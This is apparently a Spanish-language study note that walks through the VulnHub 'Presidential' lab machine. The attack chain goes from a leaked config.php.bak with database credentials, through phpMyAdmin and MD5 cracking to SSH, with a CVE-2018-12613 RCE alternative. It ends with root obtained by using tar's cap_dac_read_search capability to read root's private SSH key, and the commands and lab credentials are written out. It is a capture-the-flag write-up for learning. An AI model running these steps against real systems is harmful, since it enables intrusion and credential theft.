---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/presidential-1,500/"
formato: máquina
leido: 
aliases:
  - VulnHub Presidential
  - Presidential
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-presidential

## De qué va

Máquina **Presidential** de VulnHub (Linux, Fácil). Cadena **web → root**: un `.bak` filtra creds de BD, phpMyAdmin da creds de SSH (y RCE por CVE), y el root es una **capability** `cap_dac_read_search` sobre `tar`.

## Cadena en una línea

`votenow.local` → fuzz de vhost → `datasafe.votenow.local` → `gobuster` → `config.php.bak` con creds de BD (`votebox:...`) → **phpMyAdmin** → tabla `voting_db` con MD5 de `admin` → crack → `Stella` → `ssh admin@...:2082` (SSH en puerto no estándar) → `getcap -r /` → `tar` con `cap_dac_read_search+ep` → leo `/root/.ssh/id_rsa` con `tar` → `ssh root`.

## Foothold — .bak → phpMyAdmin → SSH

> **Técnica:** [[Fuzzing de subdominios y vhosts - matriz de referencia]] · [[Archivos .bak - fuga de código fuente]] · [[phpMyAdmin]] · [[Cracking offline - matriz de referencia]]
>
> 1. Vhost `datasafe.votenow.local`; `gobuster -x bak` → `config.php.bak` con `votebox:casoj3FFASPsbyoRP`.
> 2. phpMyAdmin con esas creds → `voting_db` → MD5 de `admin` → `john --format=raw-md5` → `Stella`.
> 3. `ssh admin@...:2082` con `admin:Stella` (SSH en **2082**). *Alternativa:* RCE por **CVE-2018-12613** (phpMyAdmin 4.8.1 LFI, `SELECT '<?php...'` en sesión + include).
> 4. **Confirma:** shell `admin`; `user.txt`.

^foothold

## Root — capability cap_dac_read_search en tar

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (capabilities) · [[Linux capabilities - cap_dac_read_search]] · [[getcap]]
>
> 1. `getcap -r / 2>/dev/null` → `/usr/bin/tar = cap_dac_read_search+ep` (ignora permisos de **lectura** DAC).
> 2. Leo la clave de root pese a los permisos:
>    ```bash
>    /usr/bin/tar -cvf root_key.tar /root/.ssh/id_rsa
>    tar -xvf root_key.tar --strip-components=1; chmod 600 id_rsa
>    ssh -i id_rsa root@...:2082
>    ```
> 3. **Confirma:** shell root.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Linux capabilities - cap_dac_read_search]] · [[phpMyAdmin]] (CVE-2018-12613) (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-presidential`)
- [ ] Candidato a zettel: **`cap_dac_read_search` en `tar`/`openssl`/etc** — no da root directo pero **lee cualquier archivo** (ignora permisos de lectura) → robás `/root/.ssh/id_rsa` o `/etc/shadow`. Distinto de `cap_setuid`. Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **CVE-2018-12613** (phpMyAdmin 4.8.1 LFI → RCE vía archivo de sesión).

## Notas

Segunda máquina del set con **capabilities** (cruza con [[@vulnhub-durian1]], que usaba `cap_setuid`): acá es `cap_dac_read_search`, que **no ejecuta como root pero lee todo** — con eso robás la `id_rsa` de root. El `.bak` → phpMyAdmin → crack es la cadena de foothold estándar; SSH está en **2082**, no 22.
